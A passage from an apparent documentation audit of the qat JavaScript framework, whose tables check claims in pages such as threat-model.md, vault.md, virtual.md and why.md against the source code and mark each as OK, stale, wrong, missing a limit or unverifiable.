| testing.md:135-146 `golden(SearchField, …)`: dimensions `['prop:size','prop:disabled']`, count 12 | — | OK | Passed. |
| testing.md:151 snapshot name `SearchField {"prop:disabled":true,"prop:size":"lg"}` | packages/test/test/__snapshots__/ui-golden.test.ts.snap:16444 | STALE | Real names put size first: `SearchField {"prop:size":"lg","prop:disabled":true}`. Also :156 "955 states over 67 components": the committed snapshot file has 952 entries over 69 components. |
| testing.md:184-192 `invariant` is a macro; dev `QX-INVARIANT`, removed by compress | compiler diagnostics.ts:86; qat/src/invariant.ts | OK | Codes exist; compress test greps it out (toolchain/test/compress.test.ts:84). |
| testing.md:195-198 the Save example's rule is `QX-INVARIANT-UNMODELED` (warning) | diagnostics.ts:90 | OK | Compiling the example gives exactly that warning ("reads `document`, which no event changes"). |
| testing.md:203-205, 214-215 `--explore`, `--json` → `{ schema: 1, components, diagnostics, written }`, depth 5, 15 s per component | toolchain/src/explore.js:239; test/src/explore.d.ts:33-60 | OK | `budget` 15 000 ms, `walk` 10 000 ms, depth 5. |
| testing.md:256-269 `explore(Checkout, { mock: { api, routes }, only, walk: 500 })`: three rules, no findings | test/src/explore.js:359 | OK | Passed verbatim (`scratch-C/shoptest/src/explore.test.ts`). |
| testing.md:271-272 `replay(Comp, sequence)` | test/src/explore.js:628 | OK | Exported from `qat/test/explore`. |
| testing.md:287-288 `--impact <ref>` / `--json` → `{ schema: 1, files, routes, pages }` | toolchain/src/impact.js:66 | OK | Real object also has `base, head, app, changed, outside, bridges`. `.github/actions/impact` exists. |
| testing.md:303-305 outside `qat test`, call `messages({ en: compiledCatalog })` | test/src/index.d.ts:43 | MISSING-LIMIT | Does not say it is imported from `qat/test` (it is not in `qat/i18n`), nor how to get a "compiled catalog" (the repo's own test uses the toolchain's internal `bundle/locale.js` + `icu.js` `compileDictionary`, packages/test/test/shop.test.ts:13-18 — no public API). |
## docs/threat-model.md

Non-OK: 1

| claim | where in code | verdict | note |
|---|---|---|---|
| The session lasts 12 hours by default; `vault.lock()` ends it (:27) | vault/src/index.ts:147 (`session: 12 * 36e5`), :253-259 | OK | |
| PBKDF2-SHA-256 at 600,000 rounds (:34, :49) | index.ts:101 `ROUNDS = 600_000`, :103 | OK | |
| AES-256-GCM with 96-bit random nonces checked against every nonce issued under the key; HKDF; WebAuthn PRF; non-extractable keys (:48-51) | index.ts:64-97, :109-111 | OK | |
| A blob is bound to its store and version, so the server cannot roll back or swap it (:19-20) | vault/src/index.ts (aad = store id + version, see docs/vault.md:86-88); server/src/vault.ts:111 (409 on a stale base) | OK | |
| Code "about 600 lines with its comments"; tests in packages/vault/test/ and examples/vault-notes/e2e/ (:52-53) | vault/src: 642 lines; test/{sync,vault}.test.ts; e2e/vault.spec.js | OK | |
| The relay (`qat dev`, `@qat/sync-server`) cannot read a sealed operation, and a changed one does not open (:17-18) | vault/src/sync.ts:27 (`sealed`) | UNVERIFIABLE | Not exercised here; vault/test/sync.test.ts covers it. |
## docs/tsx.md

Non-OK: 1

| claim | where in code | verdict | note |
|---|---|---|---|
| Everything imported from `qat` for this (`state`, `derived`, `mount`, `If`, `For`, `emits`, `expose`, …) is a compile target, and the import is removed (:17-19) | compiled scratch-D/ex/tsx-b1.tsx and tsx-b3.tsx | OK | The output imports only `branch, insert, list, on, onMount, signal, template` from `qat`. `emits` becomes a props call and `expose` becomes `props.ref?.(…)`. |
| `.qx` and `.tsx` compile to the same output (:5-6) | tsx-b1.tsx vs tsx-b2.qx | OK | Identical except `likes.update(fn)` vs `likes.set(likes() + 1)`. |
| `tsconfig` `"jsxImportSource": "qat"` (:19) | qat/package.json exports `./jsx-runtime`, `./jsx-dev-runtime` | OK | |
| `<If>/<For>/<Switch>/<Try>` as a whole result or in an array; elsewhere `QX-CONTROL-ROOT` (:47-50) | compiled tsx-ctrl.tsx: A, B and D pass; C (`const x = <If…>`) → QX-CONTROL-ROOT | OK | |
| `import './card.css' with { scope: 'component' }` (:44) | compiler/src/index.ts:149-152 | OK | |
| `Events<E>`, `Ref<H>`, `shallow` types (:29, :35-36, :103) | qat/types/index.d.ts:14, :28 | OK | |
| "write `n.set(v)` or `n.set((prev) => next)`" (:11-12, :27) | the compiler rewrites `x.set(<function literal>)` to `x.update(…)`; the runtime `set` (qat/src/reactive.ts:297) takes no updater | MISSING-LIMIT | Repro scratch-D/ex/tsx-set.tsx: `n.set(inc)` with `const inc = (v) => v + 1` stays `n.set(inc)` and stores the function. `cb.set(() => console.log(1))` on a `state<() => void>` becomes `cb.update((_v) => deep((() => console.log(1))(_v)))`: it calls the arrow and stores `undefined`. The updater form works only as an inline literal, and a function-valued state cannot be set with one. |
## docs/vault.md

Non-OK: 1

| claim | where in code | verdict | note |
|---|---|---|---|
| `persist: 'vault'` → `vaultStore` from `@qat/vault`; with `sync: true` → `syncStore` from `@qat/vault/sync` (:51-52) | compiler/src/cold.ts:26-29 (`vaultStores`), applied by toolchain/src/compress.js:90 | OK | Plain `compile()` leaves a `.js` store as written; the toolchain applies the rewrite. |
| API table: `status`, `weak` (signals), `ready`, `passkeys`, `create({ passphrase?, name?, escrow? })`, `unlock`, `recover`, `lock`, `configure({ url?, session? })` default `/__qat/vault` (:93-104) | vault/src/index.ts:147-152, :214-262; setup.ts:51, :68 | OK | |
| `@qat/vault/words` `toWords/fromWords/isWord`; `/escrow` `release()`; `/sync` `syncStore`, `sealed` (:106-110) | words.ts:21-42; escrow.ts:35; sync.ts:27, :80 | OK | |
| Server copy: `vault({ store: file(dir), owner })`, `memory()`, record `{ id, blob, version, updatedAt }`, 401 without an owner, 409 when `base` is stale (:117-131) | server/src/vault.ts:24-28, :46-51, :92, :111-112 | OK | |
| `qat dev` keeps records in `node_modules/.qat/vault`; serves `server/vault.js` at `/__qat/vault/` (:114-115) | toolchain/src/vault-server.js:4, :16-22 | OK | |
| Examples app.qx and notes.qx compile; `examples/vault-notes/e2e/vault.spec.js` exists (:28-50, :156-172) | — | OK | |
| "`<VaultUnlock>` and `<RecoveryCode>` are qat/ui components (`qat add VaultUnlock`)" (:53) | toolchain/src/add.js (by directory name) | BROKEN-EXAMPLE | Repro, in a scratch project: `qat add VaultUnlock` → `qat add: no component VaultUnlock (there are …, vault, virtual, week)`. The working command is `qat add vault`, which copies both components into `src/ui/vault/vault.qx`. |
## docs/virtual.md

Non-OK: 2

| claim | where in code | verdict | note |
|---|---|---|---|
| `virtual()` from `@qat/ui/virtual`, 1.2 kB (:3-4) | ui/package.json exports `./virtual`; size-limit 1198 B (limit 1.2 kB) | OK | |
| API: `virtual(items, { size, overscan, measure, axis })`, `v.attach(el)`, `v.total`, `v.scrollTo(i)` (:12-17, :40-48) | ui/components/virtual/virtual.ts:28-63 | OK | Overscan defaults to 4. Measured sizes use a Fenwick tree (:73-85). |
| A block or text as the row is `QX-VIRTUAL-ROW` with the fix (:35-37) | compiler/src/diagnostics.ts:122 | OK | |
| The orders.qx example compiles (:6-27) | compiler `compile()` | OK | No diagnostics. |
| TanStack Virtual 3.14.21 / React 19.2 benchmark set-up (:65-68) | benchmarks/virtual/react/package.json (react 19.2.0, @tanstack/react-virtual 3.14.21); bench.mjs exists | OK | |
| Server rendering: "Give the view's size, `view: 600`, or `initial` rows" (:52-53) | virtual.ts:28-38 `VirtualOptions` = size, overscan, axis, measure, view | WRONG | There is no `initial` option anywhere in virtual.ts. |
| Benchmark table (first render 39.6 vs 90.3 ms, …) (:70-84) | — | UNVERIFIABLE | The page itself says it is one run on a busy machine, with the official run pending. Not re-run here (needs Chrome with 4× CPU throttling). |
## docs/vitals.md

Non-OK: 1

| claim | where in code | verdict | note |
|---|---|---|---|
| Keyed by the router's pattern; without a router, `location.pathname` with numeric/UUID segments as `:id` (:16-19) | vitals/src/index.ts:42, :59 | OK | `'*'` for not-found: router/src/index.ts:230 gives `path: '*'` (the star route's `_path`). |
| One beacon per visit via `sendBeacon`; nothing sent when nothing was measured; a new entry after the page is hidden (:20-23) | index.ts:38-41, :57 | OK | |
| A non-same-origin endpoint throws with that exact message (:24-26) | index.ts:36 | OK | |
| Payload `{ $schema, version: 1, route, TTFB?, LCP?, CLS?, INP? }`; `VitalsPayload` exported (:66-77) | index.ts:18, :40 | OK | `readManifest` is exported by @qat/schemas (src/index.d.ts:45). |
| Metric definitions: CLS sums non-input shifts; INP is the max `event`/`first-input` duration with a 16 ms threshold (:41-46) | index.ts:46-56 | OK | |
| `package.json#qat.vitals` `{ endpoint, window }`; window `28d`/`12h`/`2w`/ms; flags win (:87-107) | toolchain/src/budget.js:27-56, :110-119, :188 | OK | |
| "0.6 kB gzip (CI-enforced)"; depends only on `watch` (:157-158) | size-limit: 635 B (limit 650 B); index.ts:14 | OK | |
| The browser behaviour of the metrics (LCP stops after input, INP reported after paint) (:44, :54-56) | — | UNVERIFIABLE | Needs a real browser; happy-dom has no PerformanceObserver entries. |
## docs/why.md

Non-OK: 9

Sizes measured with `node_modules/.bin/size-limit --json` on the built tree (scratch-A/size.json); size-limit's kB = 1000 B.

| claim | where in code | verdict | note |
|---|---|---|---|
| `qat` core 4,131 B, budget 4,131 B (why.md:10) | size-limit "qat core": 4131 B, limit `4131 B` | OK | |
| Budgets column (6.5 kB, 2.9 kB, 1.5·1.5·3 kB·400 B, 2 kB, 15 kB) (why.md:11-15) | root `package.json#size-limit` limits | OK | |
| Speed table = `benchmarks/js-framework-benchmark/results/phase-6a.txt` (why.md:24-44) | phase-6a.txt ratios (e.g. 01 1.036/1.045/1.020, 04 0.707/0.793/0.793, 22 1.077/1.073/1.073) | OK | matches its source file |
| Measured sizes: whole `qat` 6.47 kB, router 2.86, load 1.18 kB, store 581 B, form 1.14 kB, head 393 B, federate 1.92 kB, all first-party 14.50 kB (why.md:11-15) | size-limit today: 6.49 kB, 2.88 kB, **1.37 kB**, 590 B, 1.20 kB, 397 B, 1.95 kB, **14.90 kB** | STALE | every measured column has drifted up; load +16%, total within 100 B of its 15 kB budget, not 500 B |
| React/Angular remote shell side 732 B · 732 B (why.md:92) | size-limit `@qat/bridge-react (shell side)` 777 B, `@qat/bridge-angular (shell side)` 777 B | STALE | |
| New app from `npm create qat`, built: initial JS 4.99 kB (why.md:16) | `qat init` + `qat compress` in scratch-A/newapp: "initial JS 5.25 kB gzip" | STALE | |
| examples/shop first route's JS 10.42 kB (why.md:17) | `qat compress examples/shop`: "25 chunks, initial JS 11.41 kB gzip"; route `/` set 15.26 kB | STALE | compress.md's own shop numbers are also stale (see compress.md) |
| "Every row is within budget" (why.md:44), Phase 6a run | newer `results/phase-8.txt`: qat 08 1.053 OVER; qat-qx 07 1.053 OVER, 08 1.064 OVER; qat-tsx 08 1.054 OVER; `phase-7.txt` 1 OVER | STALE | the page presents an older run as the current state; the latest in-repo run misses the 1.05 budget on rows 07/08 |
| Official run: `bash benchmarks/official/run.sh` (why.md:48) | `benchmarks/official/` holds `run.mjs`, METHOD.md, results/ — no `run.sh` | WRONG | the command fails (`No such file`); use `node benchmarks/official/run.mjs` |
| Official table "to be filled" (why.md:55-57) | `benchmarks/official/results/smoke-2026-10-2{0,1}.md` exist (labelled SMOKE, not results) | OK | placeholder is honest; smoke runs show qat 1.14 vs solid 1.09 weighted geomean — not mentioned |
| `qat compress` 10k lines 0.35–0.5 s, target < 1 s (why.md:115) | `ci.budgets.json` `compress.10k-loc.ms`: Linux median_max 1200.6 ms, win32 1556.8 ms | MISSING-LIMIT | the CI runners measure 1.2–1.6 s, over the stated < 1 s target; the page gives only the laptop number |
| `qat dev` cold start examples/shop about 15 ms (why.md:63) | `ci.budgets.json` `dev.cold-start.shop-ms`: Linux 61 ms, win32 116 ms | MISSING-LIMIT | laptop-only number; CI medians 4–8× higher (win32 over the 100 ms target) |
| Sources "DECISIONS.md D135, D254, D156, D86, D121" and "qat-main-prompt.md §10" (why.md:10,12,68,99,123) | internal builders' files | UNVERIFIABLE | a user-facing page cites internal spec files as the evidence; `qat-main-prompt.md` is not a user document |
| `examples/federation/e2e/federation.spec.js` ("singleton merge") (why.md:91) | `federation.spec.js:27` test 'singleton merge: …' | OK | |
| `packages/language/test/ts7.test.ts`, `scripts/release-verify.mjs`, `scripts/size/first-party.js`, `benchmarks/migrate/realworld-phase6-{tsx,qx}.json`, `benchmarks/scale/results/phase-5.json` exist | all present | OK | |
